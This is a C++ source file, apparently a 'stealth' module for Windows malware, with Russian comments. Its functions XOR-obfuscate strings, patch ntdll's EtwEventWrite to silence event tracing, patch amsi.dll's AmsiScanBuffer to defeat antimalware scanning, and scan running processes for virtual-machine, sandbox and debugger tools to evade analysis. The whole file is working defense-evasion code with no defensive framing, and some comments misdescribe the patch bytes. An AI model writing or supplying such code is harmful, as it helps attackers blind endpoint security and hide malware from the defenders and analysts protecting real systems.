#include "stealth.h"
#include <tlhelp32.h>
#include <string>
#include <vector>
#include <winternl.h>

// Простая XOR-обфускация строк
static constexpr char XOR_KEY = 0x5A;

std::string g_tmp;

const char* ObfEncrypt(const char* s) {
    g_tmp = s;
    for (auto& c : g_tmp) c ^= XOR_KEY;
    return g_tmp.c_str();
}

const char* ObfDecrypt(const char* s) {
    g_tmp = s;
    for (auto& c : g_tmp) c ^= XOR_KEY;
    return g_tmp.c_str();
}

// --- ETW patch ---
void PatchETW() {
    HMODULE ntdll = LoadLibraryA("ntdll.dll");
    if (!ntdll) return;
    auto pEtw = (unsigned char*)GetProcAddress(ntdll, "EtwEventWrite");
    if (!pEtw) return;

    DWORD old;
    VirtualProtect(pEtw, 1, PAGE_EXECUTE_READWRITE, &old);
    // mov eax, 0; ret
    pEtw[0] = 0xC3;
    VirtualProtect(pEtw, 1, old, &old);
}

// --- AMSI patch ---
void PatchAMSI() {
    HMODULE amsi = LoadLibraryA("amsi.dll");
    if (!amsi) return;
    auto pAmsi = (unsigned char*)GetProcAddress(amsi, "AmsiScanBuffer");
    if (!pAmsi) return;

    DWORD old;
    VirtualProtect(pAmsi, 6, PAGE_EXECUTE_READWRITE, &old);
    // mov eax, 0x80070057; ret  — AMSI_RESULT_CLEAN
    unsigned char patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
    memcpy(pAmsi, patch, sizeof(patch));
    VirtualProtect(pAmsi, 6, old, &old);
}

// --- Проверка на песочницу по процессам ---
bool CheckProcesses() {
    const wchar_t* bad[] = {
        L"vmtoolsd.exe", L"vboxtray.exe", L"vboxservice.exe",
        L"vmwaretray.exe", L"qemu-ga.exe", L"xenservice.exe",
        L"wireshark.exe", L"procmon.exe", L"idaq.exe", L"x64dbg.exe"
    };
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    PROCESSENTRY32W pe = { sizeof(pe) };
    if (Process32FirstW(snap, &pe)) {
        do {
            for (auto* b : bad)
                if (_wcsicmp(pe.szExeFile, b) == 0) { CloseHandle(snap); return false; }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return true;
}
